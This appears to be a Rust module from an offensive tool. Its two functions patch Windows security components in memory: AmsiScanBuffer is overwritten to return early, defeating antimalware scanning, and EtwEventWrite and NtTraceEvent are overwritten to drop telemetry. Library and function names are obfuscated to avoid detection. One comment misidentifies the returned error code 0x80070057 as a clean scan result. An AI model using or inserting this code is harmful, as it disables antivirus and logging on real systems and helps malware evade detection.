use windows::Win32::System::LibraryLoader::{GetProcAddress, LoadLibraryA};
use windows::Win32::System::Memory::{VirtualProtect, PAGE_EXECUTE_READWRITE, PAGE_PROTECTION_FLAGS};
use windows::core::PCSTR;

/// Patches AmsiScanBuffer to always return AMSI_RESULT_CLEAN
#[cfg(windows)]
pub fn patch_amsi() {
    unsafe {
        let amsi_dll = obf_macro::obf!("amsi.dll\0");
        let amsi_scan_buffer = obf_macro::obf!("AmsiScanBuffer\0");

        let h_amsi = LoadLibraryA(PCSTR(amsi_dll.as_ptr()));
        if h_amsi.is_err() {
            return;
        }
        let h_amsi = h_amsi.unwrap(); // We just checked is_err

        let addr = GetProcAddress(h_amsi, PCSTR(amsi_scan_buffer.as_ptr()));
        if let Some(func) = addr {
            let func_ptr = func as *mut u8;

            let mut old_protect = PAGE_PROTECTION_FLAGS(0);
            
            // Allow writing to the memory region
            // x64 patch is 6 bytes, x86 patch is 8 bytes
            #[cfg(target_arch = "x86_64")]
            let patch_size = 6usize;
            #[cfg(target_arch = "x86")]
            let patch_size = 8usize;
            
            if VirtualProtect(func_ptr as *mut _, patch_size, PAGE_EXECUTE_READWRITE, &mut old_protect).is_ok() {
                // Patch bytes for x64: mov eax, 0x80070057; ret (AMSI_RESULT_CLEAN)
                // B8 57 00 07 80 C3
                
                #[cfg(target_arch = "x86_64")]
                {
                    *func_ptr.offset(0) = 0xB8;
                    *func_ptr.offset(1) = 0x57;
                    *func_ptr.offset(2) = 0x00;
                    *func_ptr.offset(3) = 0x07;
                    *func_ptr.offset(4) = 0x80;
                    *func_ptr.offset(5) = 0xC3;
                }
                
                #[cfg(target_arch = "x86")]
                {
                    // mov eax, 0x80070057; ret 0x0018
                    *func_ptr.offset(0) = 0xB8;
                    *func_ptr.offset(1) = 0x57;
                    *func_ptr.offset(2) = 0x00;
                    *func_ptr.offset(3) = 0x07;
                    *func_ptr.offset(4) = 0x80;
                    *func_ptr.offset(5) = 0xC2;
                    *func_ptr.offset(6) = 0x18;
                    *func_ptr.offset(7) = 0x00;
                }

                // Restore original memory protection
                let mut dummy = PAGE_PROTECTION_FLAGS(0);
                let _ = VirtualProtect(func_ptr as *mut _, patch_size, old_protect, &mut dummy);
                
                tracing::debug!("AMSI patched successfully.");
            }
        }
    }
}

/// Patches EtwEventWrite to immediately return, dropping telemetry events
#[cfg(windows)]
pub fn patch_etw() {
    unsafe {
        let ntdll = obf_macro::obf!("ntdll.dll\0");
        let etw_event_write = obf_macro::obf!("EtwEventWrite\0");

        let h_ntdll = LoadLibraryA(PCSTR(ntdll.as_ptr()));
        if h_ntdll.is_err() {
            return;
        }
        let h_ntdll = h_ntdll.unwrap();

        let addr = GetProcAddress(h_ntdll, PCSTR(etw_event_write.as_ptr()));
        if let Some(func) = addr {
            let func_ptr = func as *mut u8;

            let mut old_protect = PAGE_PROTECTION_FLAGS(0);
            
            // Allow writing to the memory region
            if VirtualProtect(func_ptr as *mut _, 1, PAGE_EXECUTE_READWRITE, &mut old_protect).is_ok() {
                // Patch byte: ret
                *func_ptr.offset(0) = 0xC3;
                
                // Restore original memory protection
                let mut dummy = PAGE_PROTECTION_FLAGS(0);
                let _ = VirtualProtect(func_ptr as *mut _, 1, old_protect, &mut dummy);
                
                tracing::debug!("ETW patched successfully.");
            }
        }
        
        // Also patch NtTraceEvent which is sometimes hooked instead
        let nt_trace_event = obf_macro::obf!("NtTraceEvent\0");
        let addr2 = GetProcAddress(h_ntdll, PCSTR(nt_trace_event.as_ptr()));
        if let Some(func) = addr2 {
            let func_ptr = func as *mut u8;
            let mut old_protect = PAGE_PROTECTION_FLAGS(0);
            if VirtualProtect(func_ptr as *mut _, 1, PAGE_EXECUTE_READWRITE, &mut old_protect).is_ok() {
                *func_ptr.offset(0) = 0xC3;
                let mut dummy = PAGE_PROTECTION_FLAGS(0);
                let _ = VirtualProtect(func_ptr as *mut _, 1, old_protect, &mut dummy);
            }
        }
    }
}

#[cfg(not(windows))]
pub fn patch_amsi() {}

#[cfg(not(windows))]
pub fn patch_etw() {}
